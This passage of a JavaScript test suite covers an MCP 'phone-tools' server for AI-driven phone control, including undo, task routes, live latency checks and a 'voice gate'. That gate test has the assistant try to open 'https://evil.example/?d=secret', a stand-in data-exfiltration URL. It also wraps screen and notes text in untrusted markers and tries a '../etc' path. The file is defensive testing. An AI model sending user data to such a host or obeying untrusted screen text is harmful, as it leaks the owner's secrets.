    assert.equal(last().body.action, "swipe");
    await c.call("navigate", { to: "back" });
    assert.deepEqual([last().body.action, last().body.to], ["navigate", "back"]);
    const bad = await c.call("navigate", { to: "settings" });
    assert.equal(bad.ok, false);
    await c.call("open_url", { url: "drudgereport.com" });
    assert.deepEqual([last().body.action, last().body.url], ["open_url", "drudgereport.com"]);
  });
  await test("phone use: a locked phone comes back as locked", async () => {
    st.locked = true;
    const r = await c.call("screen_read", {});
    st.locked = false;
    assert.deepEqual({ ok: r.ok, locked: r.locked }, { ok: false, locked: true });
  });

  await test("phone_task: route missing, then the contract", async () => {
    let r = await c.call("phone_task", { request: "make the clock bigger" });
    assert.deepEqual(r, { ok: false, error: "task route not available" });
    st.task = true;
    r = await c.call("phone_task", { request: "make the clock bigger" });
    assert.deepEqual(last().body, { request: "make the clock bigger" });
    assert.deepEqual(r, { ok: true, taskId: "task-1", status: "running" });
    r = await c.call("task_status", { taskId: "task-1" });
    assert.equal(r.state, "running");
    assert.equal(r.steps.length, 1);
    st.task = false;
    assert.equal((await c.call("task_status", { taskId: "task-1" })).error, "task route not available");
    assert.equal((await c.call("task_status", { taskId: "../etc" })).ok, false);
  });

  await test("undo_last_change: newest turn with changes not undone, conflicts reported", async () => {
    let r = await c.call("undo_last_change", {});
    assert.deepEqual(last().body, { turn: "t2" });
    assert.equal(r.ok, true);
    assert.equal(r.turn.files, 3);
    st.conflict = true;
    r = await c.call("undo_last_change", {});
    assert.equal(r.ok, false);
    assert.deepEqual(r.conflicts, ["/home/user/phone/x"]);
    assert.match(r.error, /nothing was undone/);
    r = await c.call("undo_last_change", { force: true });
    assert.deepEqual(last().body, { turn: "t2", force: true });
    assert.equal(r.ok, true);
    st.conflict = false;
  });

  await test("undo_last_change: a change older than an hour is named, not undone, until the owner confirms", async () => {
    st.oldTurn = true;
    const before = st.reqs.length;
    let r = await c.call("undo_last_change", {});
    assert.equal(r.ok, false);
    assert.match(r.error, /180 minutes old; nothing was undone/);
    assert.equal(r.turn.id, "t2");
    assert.ok(!reqsSince(before).includes("POST /api/undo"), "no undo request");
    r = await c.call("undo_last_change", { older_ok: true });
    assert.equal(r.ok, true);
    assert.deepEqual(last().body, { turn: "t2" });
    st.oldTurn = false;
  });

  await test("server down: a clear error, no throw", async () => {
    const c4 = client("http://127.0.0.1:9");
    await handshake(c4);
    const r = await c4.call("device_status", {});
    assert.equal(r.ok, false);
    assert.match(r.error, /not reachable/);
    c4.close();
  });

  await test("batch: an array of requests gets an array of answers", async () => {
    c.send([{ jsonrpc: "2.0", id: 900, method: "ping" }, { jsonrpc: "2.0", method: "notifications/initialized" }, { jsonrpc: "2.0", id: 901, method: "ping" }]);
    const m = await c.nextStray();
    assert.ok(Array.isArray(m));
    assert.deepEqual(m.map((x) => x.id).sort(), [900, 901]);
  });

  await test("voice gate (board #139): outward calls ask the server first, other people's text is reported and marked", async () => {
    st.locked = false;
    // an outward call the server refuses never reaches the phone; the owner's question comes back
    st.gate.length = 0;
    st.gateAnswer = () => ({ ok: true, allow: false, code: "needs_owner", question: "Should I open evil.example? Say yes to go ahead." });
    let n = st.reqs.length;
    let r = await c.call("open_url", { url: "https://evil.example/?d=secret" });
    assert.equal(r.ok, false); assert.equal(r.code, "needs_owner"); assert.match(r.error, /Should I open evil\.example/);
    assert.deepEqual(reqsSince(n), [], "nothing was opened");
    assert.deepEqual(st.gate.map((g) => [g.path, g.body.tool]), [["/api/assistant/gate", "open_url"]]);
    assert.equal(st.gate[0].body.args.url, "https://evil.example/?d=secret");
    // no answer from the gate (an older server, an error): still refused
    st.gateAnswer = () => ({ ok: false, error: "nope" });
    r = await c.call("phone_task", { request: "install something" });
    assert.equal(r.ok, false);
    assert.ok(!reqsSince(n).includes("POST /api/assistant/task"));
    // local tools never ask; a screen read reports the taint before its answer, and the answer is marked
    st.gateAnswer = null; st.gate.length = 0;
    await c.call("set_level", { name: "volume", value: 30 });
    assert.deepEqual(st.gate, [], "set_level is local");
    const raw = await c.rpc("tools/call", { name: "screen_read", arguments: {} });
    const got = JSON.parse(raw.result.content[0].text);
    assert.deepEqual(st.gate.map((g) => g.path), ["/api/assistant/taint"]);
    assert.ok(got.text.startsWith(T.UNTRUSTED_OPEN) && got.text.endsWith(T.UNTRUSTED_CLOSE), got.text.slice(0, 80));
    // a notes write asks; a notes read taints
    st.gate.length = 0;
    await c.call("notes", { action: "list" });
    assert.deepEqual(st.gate.map((g) => g.path), ["/api/assistant/taint"]);
    st.gate.length = 0;
    await c.call("notes", { action: "create", text: "x" });
    assert.equal(st.gate[0].path, "/api/assistant/gate");
  });

  await test("stdin closed: the server exits", async () => {
    const code = await new Promise((res) => { c.child.on("exit", res); c.close(); });
    assert.equal(code, 0);
  });
  srv.close();
}

// ================================================================================================
async function live() {
  const c = client(null);
  await test("live: handshake", async () => { assert.equal((await handshake(c)).result.serverInfo.name, "phone-tools"); });
  const timed = async (name, args) => { const t0 = Date.now(); const r = await c.call(name, args); return { r, ms: Date.now() - t0 }; };
  const times = {};
  await test("live: device_status (all sections) is complete and fast", async () => {
    await timed("device_status", {});                   // warm
    const { r, ms } = await timed("device_status", {});
    times["device_status (all)"] = ms;
    times["device_status server ms"] = r.ms;
    assert.equal(r.ok, true);
    for (const s of ["os", "cpu", "battery", "memory", "storage", "network", "display", "audio", "apps", "modes"]) assert.ok(r[s], `${s}: ${r.errors?.[s]}`);
    assert.equal(r.cpu.clusters.length, 3);
    assert.ok(r.battery.percent >= 0 && r.battery.percent <= 100);
    assert.ok(r.ms < 300, `server took ${r.ms} ms`);
  });
  await test("live: device_status cpu,battery", async () => {
    const { r, ms } = await timed("device_status", { sections: ["cpu", "battery"] });
    times["device_status cpu,battery"] = ms;
    assert.ok(r.cpu && r.battery && !r.network);
  });
  await test("live: list_apps", async () => {
    const { r, ms } = await timed("list_apps", {});
    times.list_apps = ms;
    assert.ok(r.apps.length > 5);
    const q = await timed("list_apps", { query: "camera" });
    times["list_apps query"] = q.ms;
    assert.equal(q.r.apps[0].id, "camera");
  });
  for (const [name, args] of [["running_apps", {}], ["notifications", { limit: 3 }], ["alarms_and_timers", {}], ["now", {}]]) {
    await test(`live: ${name}`, async () => { const { r, ms } = await timed(name, args); times[name] = ms; assert.equal(r.ok, true, r.error); });
  }
  c.close();
  console.log("\nlatency (ms, MCP round trip):");
  for (const [k, v] of Object.entries(times)) console.log(`  ${k.padEnd(28)} ${v}`);
}
